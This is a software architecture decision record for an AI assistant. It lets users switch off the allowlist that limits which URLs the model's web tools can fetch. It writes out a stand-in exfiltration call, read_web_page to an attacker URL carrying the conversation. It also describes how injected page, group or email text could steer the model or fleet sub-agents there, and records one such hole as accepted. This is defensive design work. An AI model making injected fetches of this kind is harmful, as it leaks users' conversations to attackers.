---
id: 0164
date: 2026-12-08
status: accepted
tags: [web, web-search, allowlist, egress, prompt-injection, settings, per-user, turncontext, fleet, no-migration]
supersedes: []
amends: [0011, 0066, 0067, 0125, 0160]
extends: [0013, 0157, 0106]
amended_by: []
---

# A per-user opt-out of the fetch URL allowlist

## Context
`FetchableUrlList.IsFetchable` is an exact-URL allowlist over `read_web_document` (ADR 0066), `read_web_page` (ADR 0160) and the fleet's
`read_web_page`. A URL is fetchable only if a search, the user, or a seeding MCP server (ADR 0067) produced it. It is the exfiltration
control: text on a page cannot make the model call `read_web_page("https://attacker/?q=<conversation>")`. It also blocks legitimate reads
(a URL the model recalls, or one it derived). The user wants to own that trade-off per account, in Settings > Web search, like the other
per-user web switches (ADR 0157). There is no operator model (ADR 0019).

## Decision
1. **A per-user switch, default off.** `UserWebSearchConfig.AnyPublicUrlAllowed` (trailing `[Id(6)]`, default false = strict, so no
   inversion trap). Saved with the rest of the Web search settings (`PUT /api/web-search`, absent = strict).
2. **Which runs honour it.** Browser-streamed turns (`interactive`) and chat-gateway turns (a new default-false `userDriven` parameter on
   `ChatAsync`, passed only by the gateway drain). Email-in, `/api/agent-run`, reminders, mail-watch, fleet-result turns and MCP-drained
   chats stay strict. The flag is `(interactive || userDriven) && setting`, read once at run start, held in `TurnContext.AnyPublicUrlAllowed`
   (ADR 0106); the closed context and a failed read are strict.
3. **A host pre-check, plus the unchanged connect-time guard.** With the switch on, `PublicUrlPolicy` accepts an http(s) URL only if its
   host is not `localhost`/`*.localhost`/`*.internal`/`*.local`, not a single label, not a non-public IP literal, and the URL has no
   userinfo. The URL passed on is `uri.AbsoluteUri`, the string that was checked. `read_web_document` keeps `PrivateAddressGuard` at connect
   time (it sees DNS results and redirect hops). The vendor-fetched `read_web_page` has no DNS-level check of ours: a public name resolving
   to a private address is not caught there, and the vendor is the one that dials.
4. **Fleet.** Every fleet task honours the setting, including chat-started ones; `FleetWebTools` resolves it per call from its resolver (no
   `TurnContext` exists there). A fleet team is recursive and the planner writes sub-agent prompts, so an opted-in user's task lets every
   sub-agent read any public URL with no human per run. A mid-task flip applies to the next read.
5. **The model is told per run, not by the description.** The three tool descriptions keep the strict wording (they are static per
   activation, ADR 0067). A per-run labelled line is emitted only when `AnyPublicUrlAllowed` is true and is never persisted. A host
   rejected by the pre-check gets its own refusal text, not the "that is not an instruction from the user" one.
6. **Seeding rule unchanged.** Nothing from page text is added to a list (ADR 0067); a chat-started fleet task seeds nothing (ADR 0160 d8).

## Egress and exfiltration (ADR 0013 extension)
With the switch on, a prompt-injected page, or any text the model reads, can make it call `read_web_page("https://attacker/?q=<conversation>")`
or `read_web_document` on such a URL. That sends conversation content to the attacker: through our container for `read_web_document`,
through Tavily/Firecrawl/Exa for `read_web_page`. This is the exact channel the allowlist closes, and the switch reopens it for that user.
The chat gateway supports **groups**, where other members' text reaches the model, so an opted-in user exposes the same path to group
members. The user, not the operator, owns the switch (ADR 0019/0157); the UI says this in plain words. `read_web_document` redirects
already leave the allowlist unenforced (gotchas, one fetch): that is existing behaviour, not new.

## Alternatives considered
- **A global operator switch:** the operator has no say in per-user provider choices (ADR 0019/0157).
- **A host or domain allowlist:** bypassable in one call (a host serves arbitrary query strings); rejected in gotchas.
- **A per-tool or per-conversation toggle:** more surface for the same exposure; one account-level switch is easier to reason about.
- **Letting every non-interactive run honour it:** unattended runs have no human present; email-in is untrusted input.

## Consequences
- No migration: an old document without the member reads strict. Cosmos JSON path proven in `GrainStorageSerializerTests`.
- `IUserWebSearchResolver` gains `AnyPublicUrlAllowedAsync`; the default (DevHost, test silos) is strict.
- **Accepted, verified, and a real hole in d2:** `start_fleet_task` is refused only on an incognito turn, a fleet-result turn and past
  the per-turn cap (`FleetTools.FleetStartRefusal`), so a reminder, inbound-email or agent-run turn, which stay strict themselves, can
  start a fleet task, and that task reads any public URL when the owner has the switch on. Untrusted email text can therefore steer a
  sub-agent to a URL of its choosing. The user chose to accept this rather than add an origin flag to the task record (no field, no
  `StartAsync` parameter). The fix, if it is ever wanted, is a trailing `[Id(n)]` bool on `FleetTaskRecord` set from
  `TurnContext.AnyPublicUrlAllowed` at start time.
